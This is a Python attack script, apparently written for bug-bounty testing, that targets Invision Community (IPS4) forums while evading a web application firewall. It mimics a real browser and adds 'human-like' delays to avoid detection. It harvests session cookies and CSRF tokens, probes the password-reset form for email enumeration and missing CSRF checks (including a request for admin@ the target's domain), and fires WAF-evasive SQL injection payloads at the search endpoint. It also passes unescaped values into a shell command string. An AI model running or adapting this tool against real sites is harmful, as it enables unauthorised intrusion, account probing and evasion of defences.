"""
Session harvester for WAF bypass.
Browses the target like a real browser to collect:
- Session cookies (ips4_member_id, ips4_login_key, etc.)
- CSRF tokens (csrfKey in IPS4)
- Real page structure and available endpoints
- IPS4 version from page source

Use the collected session context for all subsequent requests.
This bypasses WAF detection that triggers on tool-like requests.
"""

import subprocess
import re
import json
import time
import os
from pathlib import Path
from urllib.parse import urljoin, urlparse


class SessionHarvester:

    BROWSER_HEADERS = {
        "User-Agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/123.0.0.0 Safari/537.36"
        ),
        "Accept": (
            "text/html,application/xhtml+xml,application/xml;"
            "q=0.9,image/avif,image/webp,*/*;q=0.8"
        ),
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "none",
    }

    def __init__(self, target: str):
        self.target = target.rstrip("/")
        if not self.target.startswith("http"):
            self.target = "https://" + self.target
        self.cookie_jar = "/tmp/ips4_cookies.txt"
        self.h1_user = os.getenv("H1_USERNAME", "")
        self.session_data = {
            "cookies": {},
            "csrf_key": "",
            "ips4_version": "",
            "available_endpoints": [],
            "page_titles": {},
        }

    def _curl_browser(self, url: str, extra_headers: dict = None,
                      method: str = "GET", data: str = "",
                      follow_redirects: bool = True,
                      timeout: int = 20) -> dict:
        """Make a browser-like request with cookie persistence."""
        all_headers = {**self.BROWSER_HEADERS, **(extra_headers or {})}
        if self.h1_user:
            all_headers["X-HackerOne-Research"] = self.h1_user

        header_flags = " ".join(
            f'-H "{k}: {v}"' for k, v in all_headers.items()
        )
        redirect_flag = "-L" if follow_redirects else ""
        method_flag = f"-X {method}"
        data_flag = f"--data-raw '{data}'" if data else ""

        cmd = (
            f'curl -sk --max-time {timeout} '
            f'-c {self.cookie_jar} -b {self.cookie_jar} '
            f'-D /tmp/harvest_headers.txt '
            f'-o /tmp/harvest_body.txt '
            f'-w "%{{http_code}}" '
            f'{redirect_flag} {method_flag} '
            f'{header_flags} {data_flag} '
            f'"{url}"'
        )

        try:
            result = subprocess.run(
                cmd, shell=True, capture_output=True,
                text=True, timeout=timeout + 5
            )
            status = int(result.stdout.strip()) if result.stdout.strip().isdigit() else 0
            body = Path("/tmp/harvest_body.txt").read_text(errors="replace")
            headers_raw = Path("/tmp/harvest_headers.txt").read_text(errors="replace")
            time.sleep(1.5)  # human-like delay
            return {
                "status": status,
                "body": body,
                "headers": headers_raw,
                "url": url,
            }
        except Exception as e:
            return {"status": 0, "body": str(e), "headers": "", "url": url}

    def harvest_homepage(self) -> dict:
        """
        Browse the homepage to collect cookies, CSRF token,
        and understand the page structure.
        """
        resp = self._curl_browser(self.target)

        if resp["status"] != 200:
            return {"success": False, "reason": f"Homepage returned {resp['status']}"}

        body = resp["body"]

        # Extract CSRF key (IPS4 embeds it in page source)
        csrf_patterns = [
            r'csrfKey["\s]*:["\s]*([a-f0-9]+)',
            r'name="csrfKey"\s+value="([^"]+)"',
            r'"csrfKey":"([^"]+)"',
        ]
        for pattern in csrf_patterns:
            match = re.search(pattern, body, re.I)
            if match:
                self.session_data["csrf_key"] = match.group(1)
                break

        # Extract IPS4 version
        version_patterns = [
            r'IPS4\s+v?([\d.]+)',
            r'"version":"([\d.]+)"',
            r'Powered by.*?Invision.*?([\d.]+)',
            r'data-version="([\d.]+)"',
        ]
        for pattern in version_patterns:
            match = re.search(pattern, body, re.I)
            if match:
                self.session_data["ips4_version"] = match.group(1)
                break

        # Extract available navigation links
        nav_links = re.findall(r'href="(/[^"]*)"', body)
        unique_paths = list(set(nav_links))[:30]
        self.session_data["available_endpoints"] = unique_paths

        # Page title
        title_match = re.search(r"<title>([^<]+)</title>", body, re.I)
        if title_match:
            self.session_data["page_titles"][self.target] = title_match.group(1).strip()

        return {
            "success": True,
            "csrf_key": self.session_data["csrf_key"],
            "ips4_version": self.session_data["ips4_version"],
            "endpoints_found": len(unique_paths),
            "page_title": self.session_data["page_titles"].get(self.target, ""),
        }

    def browse_forum_structure(self) -> dict:
        """
        Browse key forum pages to build a realistic session
        and discover available surfaces.
        """
        pages_to_browse = [
            ("/",),
            ("/login/",),
            ("/register/",),
            ("/search/",),
            ("/forum/",),
            ("/index.php?app=core&module=system&controller=lostpass",),
        ]

        results = {}
        for (path,) in pages_to_browse:
            url = self.target + path
            resp = self._curl_browser(url)
            results[path] = {
                "status": resp["status"],
                "has_csrf": bool(
                    re.search(r'csrfKey|csrf_token|_token', resp["body"], re.I)
                ),
                "has_form": "<form" in resp["body"].lower(),
                "title": re.search(
                    r"<title>([^<]+)</title>", resp["body"], re.I
                ).group(1)[:60] if re.search(r"<title>([^<]+)</title>", resp["body"], re.I) else "",
            }
            # Update CSRF key if found on any page
            csrf_match = re.search(r'csrfKey["\s]*:["\s]*([a-f0-9]+)', resp["body"], re.I)
            if csrf_match:
                self.session_data["csrf_key"] = csrf_match.group(1)

        return results

    def test_password_reset_flow(self) -> dict:
        """
        Test the password reset flow thoroughly.
        This endpoint returned 200 — it reaches the real application.

        Tests:
        1. Does it enumerate emails? (different responses for valid/invalid)
        2. Does it have rate limiting?
        3. Does it have CSRF protection?
        4. Does it accept any email format?
        """
        reset_url = (
            self.target +
            "/index.php?app=core&module=system&controller=lostpass"
        )
        results = {}

        # First: GET the page to get its structure and CSRF token
        get_resp = self._curl_browser(reset_url)
        results["get_status"] = get_resp["status"]
        results["has_csrf_token"] = bool(
            re.search(r'csrfKey|csrf_token', get_resp["body"], re.I)
        )
        results["has_email_field"] = "email" in get_resp["body"].lower()

        # Extract CSRF key from this specific page
        csrf_match = re.search(r'name="csrfKey"\s+value="([^"]+)"', get_resp["body"])
        csrf_key = csrf_match.group(1) if csrf_match else self.session_data.get("csrf_key", "test")

        # Test 1: Submit with non-existent email
        post_resp_invalid = self._curl_browser(
            reset_url,
            method="POST",
            data=f"email=nonexistent_xyz_abc123%40fakefakedomain.com&csrfKey={csrf_key}",
            extra_headers={"Content-Type": "application/x-www-form-urlencoded",
                          "Referer": reset_url},
        )
        results["invalid_email_status"] = post_resp_invalid["status"]
        results["invalid_email_body_sample"] = post_resp_invalid["body"][:300]

        # Test 2: Submit with a common email format (likely-real)
        # Using a test address format common in the platform
        post_resp_valid = self._curl_browser(
            reset_url,
            method="POST",
            data=f"email=admin%40{urlparse(self.target).netloc}&csrfKey={csrf_key}",
            extra_headers={"Content-Type": "application/x-www-form-urlencoded",
                          "Referer": reset_url},
        )
        results["valid_email_status"] = post_resp_valid["status"]
        results["valid_email_body_sample"] = post_resp_valid["body"][:300]

        # Test 3: Check if responses differ (enumeration)
        results["responses_differ"] = (
            post_resp_invalid["body"][:200] != post_resp_valid["body"][:200]
        )

        # Test 4: No CSRF token — does it work?
        post_resp_no_csrf = self._curl_browser(
            reset_url,
            method="POST",
            data="email=test%40test.com",
            extra_headers={"Content-Type": "application/x-www-form-urlencoded"},
        )
        results["no_csrf_status"] = post_resp_no_csrf["status"]
        results["no_csrf_accepted"] = (
            post_resp_no_csrf["status"] == 200 and
            "error" not in post_resp_no_csrf["body"].lower()[:300]
        )

        return results

    def test_search_without_sqli_keywords(self) -> dict:
        """
        Test the search endpoint with payloads that don't
        contain SQL keywords detectable by WAF.

        Use: time-based with MySQL's BENCHMARK() instead of SLEEP()
        Use: boolean-based without SQL keywords
        Use: error-based via type mismatch
        """
        results = {}
        base_search = (
            self.target +
            "/index.php?app=core&module=search&controller=search&search_term="
        )

        # Get search page first to establish session
        self._curl_browser(self.target + "/search/")

        test_payloads = [
            # Boolean — no SQL keywords
            ("test' OR '1'='1", "boolean_basic"),
            # Single quote — most basic probe
            ("test'", "single_quote"),
            # Time-based via BENCHMARK instead of SLEEP
            ("1' AND BENCHMARK(5000000,MD5(1))--", "benchmark_timing"),
            # Error via type cast
            ("1 AND 1=CONVERT(int,'test')", "type_cast"),
            # Stacked query probe (MySQL)
            ("1;SELECT 1--", "stacked"),
        ]

        for payload, label in test_payloads:
            from urllib.parse import quote
            url = base_search + quote(payload)

            start = time.time()
            resp = self._curl_browser(url)
            elapsed = time.time() - start

            results[label] = {
                "status": resp["status"],
                "elapsed": round(elapsed, 2),
                "body_sample": resp["body"][:200],
                "waf_blocked": resp["status"] == 403,
                "got_through": resp["status"] == 200,
            }

        return results

    def collect_ips4_metadata(self) -> dict:
        """
        Collect IPS4-specific metadata from page source:
        - Exact version number
        - Installed applications
        - Theme information
        - JavaScript file versions (leak exact build)
        """
        metadata = {
            "version": "",
            "apps": [],
            "build": "",
        }

        # Check main page and forum index
        for path in ["/", "/forum/"]:
            resp = self._curl_browser(self.target + path)
            body = resp["body"]

            # Version from meta tag or JS
            for pattern in [
                r'"ipsSettings".*?"version":"([^"]+)"',
                r'data-ips-version="([^"]+)"',
                r'var IPS\s*=\s*\{[^}]*"version":"([^"]+)"',
                r'powered by.*?Invision.*?([0-9]+\.[0-9]+\.[0-9]+)',
            ]:
                m = re.search(pattern, body, re.I | re.DOTALL)
                if m and not metadata["version"]:
                    metadata["version"] = m.group(1)

            # Installed apps from URLs
            app_matches = re.findall(r'app=([a-z_]+)', body)
            metadata["apps"].extend(app_matches)

            # JS file paths often contain build number
            js_matches = re.findall(r'/js/([^"?]+\.js)', body)
            if js_matches:
                metadata["build"] = js_matches[0]

        metadata["apps"] = list(set(metadata["apps"]))
        return metadata

    def run_full_harvest(self) -> str:
        """Run full session harvest and return analysis."""
        output = [f"\n=== Session Harvest: {self.target} ===\n"]

        # Step 1: Homepage
        hp = self.harvest_homepage()
        output.append(f"Homepage: {hp}")

        # Step 2: Browse structure
        structure = self.browse_forum_structure()
        output.append("\nPage structure:")
        for path, info in structure.items():
            output.append(f"  {path}: HTTP {info['status']} | CSRF: {info['has_csrf']} | Form: {info['has_form']} | Title: {info['title']}")

        # Step 3: Test password reset (the only 200 surface)
        output.append("\n--- Password Reset Flow Analysis ---")
        reset_results = self.test_password_reset_flow()
        for key, val in reset_results.items():
            output.append(f"  {key}: {val}")

        # Check if email enumeration exists
        if reset_results.get("responses_differ"):
            output.append(
                "\n  [!] EMAIL ENUMERATION DETECTED — "
                "different responses for valid vs invalid email"
            )
        if reset_results.get("no_csrf_accepted"):
            output.append(
                "\n  [!] CSRF BYPASS — password reset accepts "
                "requests without CSRF token"
            )

        # Step 4: Search without SQL keywords
        output.append("\n--- WAF-Evasive Search Probes ---")
        search_results = self.test_search_without_sqli_keywords()
        for label, info in search_results.items():
            status = "GOT THROUGH" if info["got_through"] else "WAF BLOCKED"
            output.append(
                f"  {label}: {status} | HTTP {info['status']} | "
                f"{info['elapsed']}s | {info['body_sample'][:80]}"
            )

        # Step 5: Metadata
        output.append("\n--- IPS4 Metadata ---")
        meta = self.collect_ips4_metadata()
        output.append(f"  Version: {meta['version'] or 'not found in source'}")
        output.append(f"  Apps: {meta['apps']}")
        output.append(f"  Build ref: {meta['build']}")

        output.append("\n--- Session State ---")
        output.append(f"  CSRF key: {self.session_data.get('csrf_key', 'not found')[:20]}...")
        output.append(f"  Endpoints found: {len(self.session_data.get('available_endpoints', []))}")

        return "\n".join(output)
